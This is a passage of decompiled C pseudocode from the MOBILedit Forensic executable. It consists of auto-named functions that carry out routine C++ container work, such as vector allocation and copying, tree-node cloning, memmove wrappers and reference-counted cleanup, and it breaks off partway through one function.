

/* [VA: 0x14041fea0 | MOBILeditForensic.exe.c:677913] */
void FUN_14041fea0(ulonglong *param_1,ulonglong param_2,undefined8 *param_3,undefined8 *param_4)

{
  undefined4 *puVar1;
  
  if (param_2 != 0) {
    if (0x2aaaaaaaaaaaaaa < param_2) {
                    // WARNING: Subroutine does not return
      FUN_14043e8a0();
    }
    FUN_14043aa20(param_1,param_2);
    puVar1 = FUN_14042a1d0((undefined1 *)*param_3,(undefined1 *)*param_4,(undefined4 *)*param_1,
                           param_1);
    param_1[1] = (ulonglong)puVar1;
  }
  return;
}


/* [VA: 0x14041ff10 | MOBILeditForensic.exe.c:677933] */
void FUN_14041ff10(undefined8 *param_1,ulonglong param_2,undefined8 *param_3,undefined8 *param_4)

{
  ulonglong uVar1;
  undefined4 *puVar2;
  longlong lVar3;
  undefined4 *puVar4;
  undefined4 *puVar5;
  
  if (param_2 != 0) {
    if (0x666666666666666 < param_2) {
                    // WARNING: Subroutine does not return
      FUN_14043e860();
    }
    uVar1 = param_2 * 0x28;
    if (uVar1 == 0) {
      puVar4 = (undefined4 *)0x0;
    }
    else if (uVar1 < 0x1000) {
      puVar4 = (undefined4 *)FUN_140e361a4(uVar1);
    }
    else {
      if (uVar1 + 0x27 <= uVar1) {
                    // WARNING: Subroutine does not return
        FUN_1400eab20();
      }
      lVar3 = FUN_140e361a4(uVar1 + 0x27);
      if (lVar3 == 0) {
                    // WARNING: Subroutine does not return
        _invalid_parameter_noinfo_noreturn();
      }
      puVar4 = (undefined4 *)(lVar3 + 0x27U & 0xffffffffffffffe0);
      *(longlong *)(puVar4 + -2) = lVar3;
    }
    *param_1 = puVar4;
    param_1[1] = puVar4;
    param_1[2] = puVar4 + param_2 * 10;
    puVar2 = (undefined4 *)*param_4;
    for (puVar5 = (undefined4 *)*param_3; puVar5 != puVar2; puVar5 = puVar5 + 10) {
      *puVar4 = *puVar5;
      FUN_140293c50((undefined8 *)(puVar4 + 2),(undefined8 *)(puVar5 + 2));
      puVar4 = puVar4 + 10;
    }
    param_1[1] = puVar4;
  }
  return;
}


/* [VA: 0x140420020 | MOBILeditForensic.exe.c:677983] */
void FUN_140420020(undefined8 *param_1,ulonglong param_2,undefined8 *param_3,undefined8 *param_4)

{
  undefined4 *puVar1;
  longlong lVar2;
  ulonglong uVar3;
  undefined4 *puVar4;
  undefined4 *puVar5;
  
  if (param_2 != 0) {
    if (0x555555555555555 < param_2) {
                    // WARNING: Subroutine does not return
      FUN_14043e880();
    }
    uVar3 = param_2 * 0x30;
    if (uVar3 == 0) {
      puVar5 = (undefined4 *)0x0;
    }
    else if (uVar3 < 0x1000) {
      puVar5 = (undefined4 *)FUN_140e361a4(uVar3);
    }
    else {
      if (uVar3 + 0x27 <= uVar3) {
                    // WARNING: Subroutine does not return
        FUN_1400eab20();
      }
      lVar2 = FUN_140e361a4(uVar3 + 0x27);
      if (lVar2 == 0) {
                    // WARNING: Subroutine does not return
        _invalid_parameter_noinfo_noreturn();
      }
      puVar5 = (undefined4 *)(lVar2 + 0x27U & 0xffffffffffffffe0);
      *(longlong *)(puVar5 + -2) = lVar2;
    }
    *param_1 = puVar5;
    param_1[1] = puVar5;
    param_1[2] = puVar5 + param_2 * 0xc;
    puVar1 = (undefined4 *)*param_4;
    for (puVar4 = (undefined4 *)*param_3; puVar4 != puVar1; puVar4 = puVar4 + 0xc) {
      *puVar5 = *puVar4;
      *(undefined8 *)(puVar5 + 2) = *(undefined8 *)(puVar4 + 2);
      FUN_140293c50((undefined8 *)(puVar5 + 4),(undefined8 *)(puVar4 + 4));
      puVar5 = puVar5 + 0xc;
    }
    param_1[1] = puVar5;
  }
  return;
}


/* [VA: 0x140420130 | MOBILeditForensic.exe.c:678034] */
void FUN_140420130(undefined8 *param_1,ulonglong param_2,undefined8 *param_3,longlong *param_4)

{
  longlong *plVar1;
  longlong lVar2;
  longlong *plVar3;
  ulonglong uVar4;
  longlong *plVar5;
  undefined8 *puVar6;
  longlong *plVar7;
  
  if (param_2 != 0) {
    if (0xfffffffffffffff < param_2) {
                    // WARNING: Subroutine does not return
      FUN_14043e8e0();
    }
    uVar4 = param_2 * 0x10;
    plVar3 = (longlong *)0x0;
    puVar6 = param_3;
    plVar7 = param_4;
    if (uVar4 != 0) {
      if (uVar4 < 0x1000) {
        plVar3 = (longlong *)FUN_140e361a4(uVar4);
      }
      else {
        if (uVar4 + 0x27 <= uVar4) {
                    // WARNING: Subroutine does not return
          FUN_1400eab20();
        }
        lVar2 = FUN_140e361a4(uVar4 + 0x27);
        if (lVar2 == 0) {
                    // WARNING: Subroutine does not return
          _invalid_parameter_noinfo_noreturn();
        }
        plVar3 = (longlong *)(lVar2 + 0x27U & 0xffffffffffffffe0);
        plVar3[-1] = lVar2;
      }
    }
    *param_1 = plVar3;
    param_1[1] = plVar3;
    param_1[2] = plVar3 + param_2 * 2;
    plVar1 = (longlong *)*param_4;
    for (plVar5 = (longlong *)*param_3; plVar5 != plVar1; plVar5 = plVar5 + 2) {
      *plVar3 = 0;
      plVar3[1] = 0;
      lVar2 = FUN_140e361a4(0x58);
      *(longlong *)lVar2 = lVar2;
      *(longlong *)(lVar2 + 8) = lVar2;
      *(longlong *)(lVar2 + 0x10) = lVar2;
      *(undefined2 *)(lVar2 + 0x18) = 0x101;
      *plVar3 = lVar2;
      FUN_140420320(plVar3,plVar5,puVar6,plVar7);
      plVar3 = plVar3 + 2;
    }
    param_1[1] = plVar3;
  }
  return;
}


/* [VA: 0x140420270 | MOBILeditForensic.exe.c:678095] */
void FUN_140420270(longlong *param_1,longlong *param_2,undefined8 param_3,undefined8 param_4)

{
  char cVar1;
  longlong *plVar2;
  longlong *plVar3;
  longlong lVar4;
  longlong lVar5;
  longlong *plVar6;
  undefined8 *puVar7;
  
  puVar7 = FUN_140420610(param_1,*(undefined8 **)(*param_2 + 8),*param_1,param_4);
  *(undefined8 **)(*param_1 + 8) = puVar7;
  plVar2 = (longlong *)*param_1;
  param_1[1] = param_2[1];
  plVar3 = (longlong *)plVar2[1];
  if (*(char *)((longlong)plVar3 + 0x19) != '\0') {
    *plVar2 = (longlong)plVar2;
    *(longlong *)(*param_1 + 0x10) = *param_1;
    return;
  }
  cVar1 = *(char *)(*plVar3 + 0x19);
  plVar6 = (longlong *)*plVar3;
  while (cVar1 == '\0') {
    cVar1 = *(char *)(*plVar6 + 0x19);
    plVar3 = plVar6;
    plVar6 = (longlong *)*plVar6;
  }
  *plVar2 = (longlong)plVar3;
  lVar4 = *(longlong *)(*param_1 + 8);
  lVar5 = *(longlong *)(lVar4 + 0x10);
  cVar1 = *(char *)(lVar5 + 0x19);
  while (cVar1 == '\0') {
    cVar1 = *(char *)(*(longlong *)(lVar5 + 0x10) + 0x19);
    lVar4 = lVar5;
    lVar5 = *(longlong *)(lVar5 + 0x10);
  }
  *(longlong *)(*param_1 + 0x10) = lVar4;
  return;
}


/* [VA: 0x140420320 | MOBILeditForensic.exe.c:678138] */
void FUN_140420320(longlong *param_1,longlong *param_2,undefined8 param_3,undefined8 param_4)

{
  char cVar1;
  longlong *plVar2;
  longlong *plVar3;
  longlong lVar4;
  longlong lVar5;
  longlong *plVar6;
  undefined8 *puVar7;
  
  puVar7 = FUN_140420760(param_1,*(undefined8 **)(*param_2 + 8),*param_1,param_4);
  *(undefined8 **)(*param_1 + 8) = puVar7;
  plVar2 = (longlong *)*param_1;
  param_1[1] = param_2[1];
  plVar3 = (longlong *)plVar2[1];
  if (*(char *)((longlong)plVar3 + 0x19) != '\0') {
    *plVar2 = (longlong)plVar2;
    *(longlong *)(*param_1 + 0x10) = *param_1;
    return;
  }
  cVar1 = *(char *)(*plVar3 + 0x19);
  plVar6 = (longlong *)*plVar3;
  while (cVar1 == '\0') {
    cVar1 = *(char *)(*plVar6 + 0x19);
    plVar3 = plVar6;
    plVar6 = (longlong *)*plVar6;
  }
  *plVar2 = (longlong)plVar3;
  lVar4 = *(longlong *)(*param_1 + 8);
  lVar5 = *(longlong *)(lVar4 + 0x10);
  cVar1 = *(char *)(lVar5 + 0x19);
  while (cVar1 == '\0') {
    cVar1 = *(char *)(*(longlong *)(lVar5 + 0x10) + 0x19);
    lVar4 = lVar5;
    lVar5 = *(longlong *)(lVar5 + 0x10);
  }
  *(longlong *)(*param_1 + 0x10) = lVar4;
  return;
}


/* [VA: 0x1404203f0 | MOBILeditForensic.exe.c:678181] */
longlong FUN_1404203f0(void *param_1,longlong param_2,void *param_3)

{
  memmove(param_3,param_1,param_2 - (longlong)param_1);
  return (param_2 - (longlong)param_1) + (longlong)param_3;
}


/* [VA: 0x140420420 | MOBILeditForensic.exe.c:678190] */
longlong FUN_140420420(void *param_1,longlong param_2,void *param_3)

{
  memmove(param_3,param_1,param_2 - (longlong)param_1);
  return (param_2 - (longlong)param_1) + (longlong)param_3;
}


/* [VA: 0x140420450 | MOBILeditForensic.exe.c:678199] */
longlong FUN_140420450(void *param_1,size_t param_2,void *param_3)

{
  memmove(param_3,param_1,param_2);
  return param_2 + (longlong)param_3;
}


/* [VA: 0x140420480 | MOBILeditForensic.exe.c:678208] */
longlong FUN_140420480(void *param_1,size_t param_2,void *param_3)

{
  memmove(param_3,param_1,param_2);
  return param_2 + (longlong)param_3;
}


/* [VA: 0x1404204b0 | MOBILeditForensic.exe.c:678217] */
longlong FUN_1404204b0(void *param_1,size_t param_2,void *param_3)

{
  memmove(param_3,param_1,param_2);
  return param_2 + (longlong)param_3;
}


/* [VA: 0x1404204e0 | MOBILeditForensic.exe.c:678226] */
undefined4 * FUN_1404204e0(longlong param_1,longlong param_2,undefined4 *param_3,undefined8 param_4)

{
  ulonglong uVar1;
  ulonglong *puVar2;
  ulonglong *puVar3;
  ulonglong *puVar4;
  longlong *plVar5;
  
  if (param_2 != 0) {
    puVar3 = (ulonglong *)(param_1 + 0x20);
    puVar4 = (ulonglong *)(param_3 + 0xc);
    do {
      puVar2 = puVar3 + -3;
      *param_3 = (int)puVar3[-4];
      if (puVar4 + -5 != puVar2) {
        if (0xf < *puVar3) {
          puVar2 = (ulonglong *)*puVar2;
        }
        FUN_140295800((longlong *)(puVar4 + -5),puVar2,puVar3[-1]);
      }
      *(char *)(puVar4 + -1) = (char)puVar3[1];
      if (puVar4 != puVar3 + 2) {
        uVar1 = *puVar4;
        plVar5 = *(longlong **)(uVar1 + 8);
        FUN_1403e9060(puVar4,puVar4,plVar5);
        *(ulonglong *)(uVar1 + 8) = uVar1;
        *(ulonglong *)uVar1 = uVar1;
        *(ulonglong *)(uVar1 + 0x10) = uVar1;
        puVar4[1] = 0;
        FUN_140420320((longlong *)puVar4,(longlong *)(puVar3 + 2),plVar5,param_4);
      }
      puVar2 = puVar3 + 4;
      if (puVar4 + 2 != puVar2) {
        if (0xf < puVar3[7]) {
          puVar2 = (ulonglong *)*puVar2;
        }
        FUN_140295800((longlong *)(puVar4 + 2),puVar2,puVar3[6]);
      }
      param_3 = param_3 + 0x18;
      puVar4 = puVar4 + 0xc;
      puVar3 = puVar3 + 0xc;
      param_2 = param_2 + -1;
    } while (param_2 != 0);
  }
  return param_3;
}


/* [VA: 0x1404205e0 | MOBILeditForensic.exe.c:678276] */
longlong FUN_1404205e0(void *param_1,size_t param_2,void *param_3)

{
  memmove(param_3,param_1,param_2);
  return param_2 + (longlong)param_3;
}


/* [VA: 0x140420610 | MOBILeditForensic.exe.c:678285] */
undefined8 *
FUN_140420610(undefined8 *param_1,undefined8 *param_2,undefined8 param_3,undefined8 param_4)

{
  longlong *plVar1;
  undefined8 *puVar2;
  undefined8 *puVar3;
  longlong *plVar4;
  
  puVar3 = (undefined8 *)*param_1;
  puVar2 = puVar3;
  if (*(char *)((longlong)param_2 + 0x19) == '\0') {
    puVar2 = (undefined8 *)FUN_140e361a4(0x68);
    FUN_140293c50(puVar2 + 4,param_2 + 4);
    plVar4 = puVar2 + 8;
    plVar1 = param_2 + 8;
    *(undefined1 *)(puVar2 + 0xc) = 0xff;
                    // WARNING (jumptable): Sanity check requires truncation of jumptable
                    // WARNING: Could not find normalized switch variable to match jumptable
    switch(*(undefined1 *)(param_2 + 0xc)) {
    case 0:
      *plVar4 = *plVar1;
      *(undefined1 *)(puVar2 + 0xc) = 0;
      break;
    case 1:
      *plVar4 = *plVar1;
      *(undefined1 *)(puVar2 + 0xc) = 1;
      break;
    case 2:
      FUN_140293c50(plVar4,plVar1);
      *(undefined1 *)(puVar2 + 0xc) = 2;
      break;
    case 3:
      FUN_14041bf80(plVar4,0,plVar1);
      *(undefined1 *)(puVar2 + 0xc) = 3;
      break;
    case 4:
      *(undefined1 *)(puVar2 + 0xc) = 4;
    }
    *puVar2 = puVar3;
    puVar2[2] = puVar3;
    *(undefined2 *)(puVar2 + 3) = 0;
    puVar2[1] = param_3;
    *(undefined1 *)(puVar2 + 3) = *(undefined1 *)(param_2 + 3);
    puVar3 = FUN_140420610(param_1,(undefined8 *)*param_2,puVar2,param_4);
    *puVar2 = puVar3;
    puVar3 = FUN_140420610(param_1,(undefined8 *)param_2[2],puVar2,param_4);
    puVar2[2] = puVar3;
  }
  return puVar2;
}


/* [VA: 0x140420760 | MOBILeditForensic.exe.c:678339] */
undefined8 *
FUN_140420760(undefined8 *param_1,undefined8 *param_2,undefined8 param_3,undefined8 param_4)

{
  undefined8 *puVar1;
  undefined8 *puVar2;
  
  puVar2 = (undefined8 *)*param_1;
  if (*(char *)((longlong)param_2 + 0x19) == '\0') {
    puVar1 = (undefined8 *)FUN_140e361a4(0x58);
    *(undefined4 *)(puVar1 + 4) = *(undefined4 *)(param_2 + 4);
    *(undefined4 *)(puVar1 + 5) = *(undefined4 *)(param_2 + 5);
    puVar1[6] = param_2[6];
    FUN_140293c50(puVar1 + 7,param_2 + 7);
    *puVar1 = puVar2;
    puVar1[2] = puVar2;
    *(undefined2 *)(puVar1 + 3) = 0;
    puVar1[1] = param_3;
    *(undefined1 *)(puVar1 + 3) = *(undefined1 *)(param_2 + 3);
    puVar2 = FUN_140420760(param_1,(undefined8 *)*param_2,puVar1,param_4);
    *puVar1 = puVar2;
    puVar2 = FUN_140420760(param_1,(undefined8 *)param_2[2],puVar1,param_4);
    puVar1[2] = puVar2;
    puVar2 = puVar1;
  }
  return puVar2;
}


/* [VA: 0x140420840 | MOBILeditForensic.exe.c:678369] */
undefined8 * FUN_140420840(undefined8 *param_1,undefined8 *param_2)

{
  longlong *plVar1;
  undefined8 uVar2;
  undefined8 *puVar3;
  longlong *plVar4;
  
  uVar2 = *param_1;
  puVar3 = (undefined8 *)FUN_140e361a4(0x68);
  FUN_140293c50(puVar3 + 4,param_2);
  plVar4 = puVar3 + 8;
  plVar1 = param_2 + 4;
  *(undefined1 *)(puVar3 + 0xc) = 0xff;
                    // WARNING (jumptable): Sanity check requires truncation of jumptable
                    // WARNING: Could not find normalized switch variable to match jumptable
  switch(*(undefined1 *)(param_2 + 8)) {
  case 0:
    *plVar4 = *plVar1;
    *(undefined1 *)(puVar3 + 0xc) = 0;
    break;
  case 1:
    *plVar4 = *plVar1;
    *(undefined1 *)(puVar3 + 0xc) = 1;
    break;
  case 2:
    FUN_140293c50(plVar4,plVar1);
    *(undefined1 *)(puVar3 + 0xc) = 2;
    break;
  case 3:
    FUN_14041bf80(plVar4,0,plVar1);
    *(undefined1 *)(puVar3 + 0xc) = 3;
    break;
  case 4:
    *(undefined1 *)(puVar3 + 0xc) = 4;
  }
  *puVar3 = uVar2;
  puVar3[1] = uVar2;
  puVar3[2] = uVar2;
  *(undefined2 *)(puVar3 + 3) = 0;
  return puVar3;
}


/* [VA: 0x140420930 | MOBILeditForensic.exe.c:678414] */
undefined8 * FUN_140420930(undefined8 *param_1,undefined4 *param_2)

{
  undefined8 uVar1;
  undefined8 *puVar2;
  
  uVar1 = *param_1;
  puVar2 = (undefined8 *)FUN_140e361a4(0x58);
  *(undefined4 *)(puVar2 + 4) = *param_2;
  *(undefined4 *)(puVar2 + 5) = param_2[2];
  puVar2[6] = *(undefined8 *)(param_2 + 4);
  FUN_140293c50(puVar2 + 7,(undefined8 *)(param_2 + 6));
  *puVar2 = uVar1;
  puVar2[1] = uVar1;
  puVar2[2] = uVar1;
  *(undefined2 *)(puVar2 + 3) = 0;
  return puVar2;
}


/* [VA: 0x1404209b0 | MOBILeditForensic.exe.c:678435] */
undefined8 *
FUN_1404209b0(undefined8 *param_1,undefined1 *param_2,undefined1 *param_3,undefined8 *param_4)

{
  undefined1 uVar1;
  
  for (; param_2 != param_3; param_2 = param_2 + 1) {
    uVar1 = *param_2;
    if ((ulonglong)param_4[3] < param_4[2] + 1) {
      (**(code **)*param_4)(param_4);
    }
    *(undefined1 *)(param_4[2] + param_4[1]) = uVar1;
    param_4[2] = param_4[2] + 1;
  }
  *param_1 = param_2;
  param_1[1] = param_4;
  return param_1;
}


/* [VA: 0x140420a40 | MOBILeditForensic.exe.c:678456] */
longlong FUN_140420a40(void *param_1,longlong param_2,void *param_3)

{
  memmove(param_3,param_1,param_2 - (longlong)param_1);
  return (param_2 - (longlong)param_1) + (longlong)param_3;
}


/* [VA: 0x140420a70 | MOBILeditForensic.exe.c:678465] */
undefined8 *
FUN_140420a70(undefined8 *param_1,undefined1 *param_2,undefined1 *param_3,undefined8 *param_4)

{
  undefined1 uVar1;
  
  for (; param_2 != param_3; param_2 = param_2 + 1) {
    uVar1 = *param_2;
    if ((ulonglong)param_4[3] < param_4[2] + 1) {
      (**(code **)*param_4)(param_4);
    }
    *(undefined1 *)(param_4[2] + param_4[1]) = uVar1;
    param_4[2] = param_4[2] + 1;
  }
  *param_1 = param_2;
  param_1[1] = param_4;
  return param_1;
}


/* [VA: 0x140420b50 | MOBILeditForensic.exe.c:678486] */
void FUN_140420b50(longlong param_1)

{
  longlong *plVar1;
  int *piVar2;
  int iVar3;
  longlong *plVar4;
  longlong lVar5;
  
  FUN_140436ec0((longlong *)(param_1 + 0x20));
  FUN_140421930(param_1 + 0x10,param_1 + 0x10,*(longlong **)(*(longlong *)(param_1 + 0x10) + 8));
  thunk_FUN_140e3676c(*(void **)(param_1 + 0x10));
  plVar4 = *(longlong **)(param_1 + 8);
  if (plVar4 != (longlong *)0x0) {
    LOCK();
    plVar1 = plVar4 + 1;
    lVar5 = *plVar1;
    *(int *)plVar1 = (int)*plVar1 + -1;
    UNLOCK();
    if ((int)lVar5 == 1) {
      (**(code **)*plVar4)(plVar4);
      LOCK();
      piVar2 = (int *)((longlong)plVar4 + 0xc);
      iVar3 = *piVar2;
      *piVar2 = *piVar2 + -1;
      UNLOCK();
      if (iVar3 == 1) {
        (**(code **)(*plVar4 + 8))(plVar4);
      }
    }
  }
  return;
}


/* [VA: 0x140420bd0 | MOBILeditForensic.exe.c:678522] */
void FUN_140420bd0(longlong param_1,longlong param_2)

{
  for (; param_1 != param_2; param_1 = param_1 + 0x28) {
    FUN_140436d00(param_1);
  }
  return;
}


/* [VA: 0x140420c10 | MOBILeditForensic.exe.c:678533] */
void FUN_140420c10(longlong param_1,longlong param_2)

{
  for (; param_1 != param_2; param_1 = param_1 + 0x30) {
    FUN_1403ea910(param_1);
  }
  return;
}


/* [VA: 0x140420c50 | MOBILeditForensic.exe.c:678544] */
void FUN_140420c50(longlong param_1,longlong param_2)

{
  for (; param_1 != param_2; param_1 = param_1 + 0x60) {
    FUN_1404370d0(param_1);
  }
  return;
}


/* [VA: 0x140420c90 | MOBILeditForensic.exe.c:678555] */
void FUN_140420c90(longlong *param_1,longlong *param_2)

{
  undefined8 *puVar1;
  
  for (; param_1 != param_2; param_1 = param_1 + 1) {
    puVar1 = (undefined8 *)*param_1;
    if (puVar1 != (undefined8 *)0x0) {
      (**(code **)*puVar1)(puVar1,1);
    }
  }
  return;
}


/* [VA: 0x140420cd0 | MOBILeditForensic.exe.c:678571] */
void FUN_140420cd0(longlong *param_1,longlong *param_2)

{
  for (; param_1 != param_2; param_1 = param_1 + 2) {
    FUN_1403e9060(param_1,param_1,*(longlong **)(*param_1 + 8));
    thunk_FUN_140e3676c((void *)*param_1);
  }
  return;
}


/* [VA: 0x140420d30 | MOBILeditForensic.exe.c:678583] */
undefined8 * FUN_140420d30(longlong *param_1,undefined8 *param_2,undefined4 *param_3)

{
  longlong lVar1;
  longlong *plVar2;
  longlong *plVar3;
  uint uVar4;
  longlong *local_48;
  longlong *plStack_40;
  longlong *local_38;
  uint uStack_30;
  undefined4 uStack_2c;
  
  lVar1 = *param_1;
  uVar4 = 0;
  plStack_40 = (longlong *)0x0;
  local_48 = param_1;
  plVar2 = (longlong *)FUN_140e361a4(0x58);
  *(undefined4 *)(plVar2 + 4) = *param_3;
  *(undefined4 *)(plVar2 + 5) = param_3[2];
  plVar2[6] = *(longlong *)(param_3 + 4);
  plStack_40 = plVar2;
  FUN_140293c50(plVar2 + 7,(undefined8 *)(param_3 + 6));
  *plVar2 = lVar1;
  plVar2[1] = lVar1;
  plVar2[2] = lVar1;
  *(undefined2 *)(plVar2 + 3) = 0;
  local_38 = *(longlong **)(*param_1 + 8);
  if (*(char *)((longlong)local_38 + 0x19) == '\0') {
    plVar3 = local_38;
    do {
      local_38 = plVar3;
      if (*(uint *)(plVar2 + 4) < *(uint *)(local_38 + 4)) {
        plVar3 = (longlong *)*local_38;
      }
      else {
        plVar3 = (longlong *)local_38[2];
      }
    } while (*(char *)((longlong)plVar3 + 0x19) == '\0');
    uVar4 = (uint)(*(uint *)(plVar2 + 4) < *(uint *)(local_38 + 4));
  }
  uStack_30 = uVar4;
  if (param_1[1] != 0x2e8ba2e8ba2e8ba) {
    plStack_40 = (longlong *)CONCAT44(uStack_2c,uVar4);
    local_48 = local_38;
    plVar2 = FUN_14043d070(param_1,(longlong *)&local_48,plVar2);
    *param_2 = plVar2;
    *(undefined1 *)(param_2 + 1) = 1;
    return param_2;
  }
                    // WARNING: Subroutine does not return
  FUN_14010ca90();
}


/* [VA: 0x140420e40 | MOBILeditForensic.exe.c:678639] */
longlong * FUN_140420e40(longlong *param_1,longlong *param_2,uint *param_3,longlong *param_4)

{
  longlong lVar1;
  ulonglong uVar2;
  undefined4 uVar3;
  longlong *plVar4;
  undefined4 *puVar5;
  ulonglong *puVar6;
  bool bVar7;
  longlong local_68;
  longlong lStack_60;
  longlong local_58 [4];
  
  plVar4 = FUN_140421e60(param_1,local_58,param_3);
  local_68 = *plVar4;
  lStack_60 = plVar4[1];
  lVar1 = plVar4[2];
  if (*(char *)(lVar1 + 0x19) == '\0') {
    bVar7 = *param_3 < *(uint *)(lVar1 + 0x20);
    if (*param_3 == *(uint *)(lVar1 + 0x20)) {
      if (*(longlong *)(param_3 + 2) == *(longlong *)(lVar1 + 0x28)) {
        uVar3 = FUN_14041eed0((undefined8 *)(param_3 + 4),(undefined8 *)(lVar1 + 0x30));
        bVar7 = (bool)((byte)uVar3 >> 7);
      }
      else {
        bVar7 = *(longlong *)(param_3 + 2) < *(longlong *)(lVar1 + 0x28);
      }
    }
    if (bVar7 == false) {
      *param_2 = lVar1;
      *(undefined1 *)(param_2 + 1) = 0;
      return param_2;
    }
  }
  if (param_1[1] == 0x276276276276276) {
                    // WARNING: Subroutine does not return
    FUN_14010ca90();
  }
  lVar1 = *param_1;
  plVar4 = (longlong *)FUN_140e361a4(0x68);
  *(uint *)(plVar4 + 4) = *param_3;
  plVar4[5] = *(longlong *)(param_3 + 2);
  FUN_140293c50(plVar4 + 6,(undefined8 *)(param_3 + 4));
  puVar6 = (ulonglong *)(plVar4 + 10);
  *puVar6 = 0;
  plVar4[0xb] = 0;
  plVar4[0xc] = 0;
  uVar2 = (param_4[1] - *param_4) / 0x60;
  if (uVar2 != 0) {
    if (0x2aaaaaaaaaaaaaa < uVar2) {
                    // WARNING: Subroutine does not return
      FUN_14043e8a0();
    }
    FUN_14043aa20(puVar6,uVar2);
    puVar5 = FUN_14042a1d0((undefined1 *)*param_4,(undefined1 *)param_4[1],(undefined4 *)*puVar6,
                           puVar6);
    plVar4[0xb] = (longlong)puVar5;
  }
  *plVar4 = lVar1;
  plVar4[1] = lVar1;
  plVar4[2] = lVar1;
  *(undefined2 *)(plVar4 + 3) = 0;
  plVar4 = FUN_14043ce10(param_1,&local_68,plVar4);
  *param_2 = (longlong)plVar4;
  *(undefined1 *)(param_2 + 1) = 1;
  return param_2;
}


/* [VA: 0x140421000 | MOBILeditForensic.exe.c:678710] */
void FUN_140421000(longlong param_1,undefined4 *param_2,undefined8 param_3,undefined8 param_4)

{
  longlong *plVar1;
  undefined4 *puVar2;
  longlong lVar3;
  
  puVar2 = *(undefined4 **)(param_1 + 8);
  *puVar2 = *param_2;
  FUN_140293c50((undefined8 *)(puVar2 + 2),(undefined8 *)(param_2 + 2));
  *(undefined1 *)(puVar2 + 10) = *(undefined1 *)(param_2 + 10);
  plVar1 = (longlong *)(puVar2 + 0xc);
  *plVar1 = 0;
  *(undefined8 *)(puVar2 + 0xe) = 0;
  lVar3 = FUN_140e361a4(0x58);
  *(longlong *)lVar3 = lVar3;
  *(longlong *)(lVar3 + 8) = lVar3;
  *(longlong *)(lVar3 + 0x10) = lVar3;
  *(undefined2 *)(lVar3 + 0x18) = 0x101;
  *plVar1 = lVar3;
  FUN_140420320(plVar1,(longlong *)(param_2 + 0xc),param_3,param_4);
  FUN_140293c50((undefined8 *)(puVar2 + 0x10),(undefined8 *)(param_2 + 0x10));
  *(longlong *)(param_1 + 8) = *(longlong *)(param_1 + 8) + 0x60;
  return;
}


/* [VA: 0x1404210b0 | MOBILeditForensic.exe.c:678738] */
void FUN_1404210b0(longlong param_1,undefined4 *param_2)

{
  undefined4 *puVar1;
  
  puVar1 = *(undefined4 **)(param_1 + 8);
  *puVar1 = *param_2;
  FUN_140293c50((undefined8 *)(puVar1 + 2),(undefined8 *)(param_2 + 2));
  *(longlong *)(param_1 + 8) = *(longlong *)(param_1 + 8) + 0x28;
  return;
}


/* [VA: 0x1404210e0 | MOBILeditForensic.exe.c:678752] */
void FUN_1404210e0(longlong param_1,undefined4 *param_2)

{
  undefined4 *puVar1;
  
  puVar1 = *(undefined4 **)(param_1 + 8);
  *puVar1 = *param_2;
  *(undefined8 *)(puVar1 + 2) = *(undefined8 *)(param_2 + 2);
  FUN_140293c50((undefined8 *)(puVar1 + 4),(undefined8 *)(param_2 + 4));
  *(longlong *)(param_1 + 8) = *(longlong *)(param_1 + 8) + 0x30;
  return;
}


/* [VA: 0x140421120 | MOBILeditForensic.exe.c:678767] */
void FUN_140421120(longlong param_1,longlong *param_2,undefined8 param_3,undefined8 param_4)

{
  longlong *plVar1;
  longlong lVar2;
  
  plVar1 = *(longlong **)(param_1 + 8);
  *plVar1 = 0;
  plVar1[1] = 0;
  lVar2 = FUN_140e361a4(0x58);
  *(longlong *)lVar2 = lVar2;
  *(longlong *)(lVar2 + 8) = lVar2;
  *(longlong *)(lVar2 + 0x10) = lVar2;
  *(undefined2 *)(lVar2 + 0x18) = 0x101;
  *plVar1 = lVar2;
  FUN_140420320(plVar1,param_2,param_3,param_4);
  *(longlong *)(param_1 + 8) = *(longlong *)(param_1 + 8) + 0x10;
  return;
}


/* [VA: 0x140421190 | MOBILeditForensic.exe.c:678789] */
void FUN_140421190(longlong param_1,undefined4 *param_2)

{
  FUN_14042fef0(*(undefined8 *)(param_1 + 0x10),*(undefined4 **)(param_1 + 8),param_2);
  *(longlong *)(param_1 + 8) = *(longlong *)(param_1 + 8) + 0x60;
  return;
}


/* [VA: 0x140421220 | MOBILeditForensic.exe.c:678799] */
void FUN_140421220(longlong param_1,undefined8 *param_2)

{
  FUN_140293c50(*(undefined8 **)(param_1 + 8),param_2);
  *(longlong *)(param_1 + 8) = *(longlong *)(param_1 + 8) + 0x20;
  return;
}


/* [VA: 0x140421250 | MOBILeditForensic.exe.c:678809] */
void FUN_140421250(longlong param_1,undefined4 *param_2)

{
  FUN_14042fef0(param_1,*(undefined4 **)(param_1 + 8),param_2);
  *(longlong *)(param_1 + 8) = *(longlong *)(param_1 + 8) + 0x60;
  return;
}


/* [VA: 0x1404212a0 | MOBILeditForensic.exe.c:678819] */
void FUN_1404212a0(longlong *param_1,undefined8 *param_2)

{
  longlong *plVar1;
  
  plVar1 = (longlong *)param_1[1];
  if (plVar1 != (longlong *)param_1[2]) {
    FUN_140293c50(plVar1,param_2);
    param_1[1] = param_1[1] + 0x20;
    return;
  }
  FUN_14030de90(param_1,plVar1,param_2);
  return;
}


/* [VA: 0x1404212e0 | MOBILeditForensic.exe.c:678836] */
void FUN_1404212e0(longlong *param_1,undefined4 *param_2)

{
  undefined4 *puVar1;
  
  puVar1 = (undefined4 *)param_1[1];
  if (puVar1 != (undefined4 *)param_1[2]) {
    FUN_14042fef0(param_1,puVar1,param_2);
    param_1[1] = param_1[1] + 0x60;
    return;
  }
  FUN_140421360(param_1,puVar1,param_2);
  return;
}


/* [VA: 0x140421360 | MOBILeditForensic.exe.c:678853] */
undefined4 * FUN_140421360(longlong *param_1,undefined4 *param_2,undefined4 *param_3)

{
  ulonglong uVar1;
  ulonglong uVar2;
  longlong lVar3;
  void *pvVar4;
  longlong lVar5;
  size_t sVar6;
  longlong lVar7;
  undefined4 *puVar8;
  void *pvVar9;
  undefined4 *puVar10;
  ulonglong uVar11;
  
  lVar5 = *param_1;
  lVar7 = ((longlong)param_2 - lVar5) / 6 + ((longlong)param_2 - lVar5 >> 0x3f);
  lVar3 = (param_1[1] - lVar5) / 0x60;
  if (lVar3 == 0x2aaaaaaaaaaaaaa) {
                    // WARNING: Subroutine does not return
    FUN_14043e8a0();
  }
  uVar1 = lVar3 + 1;
  uVar2 = (param_1[2] - lVar5) / 0x60;
  if (0x2aaaaaaaaaaaaaa - (uVar2 >> 1) < uVar2) {
    uVar11 = 0xffffffffffffffc0;
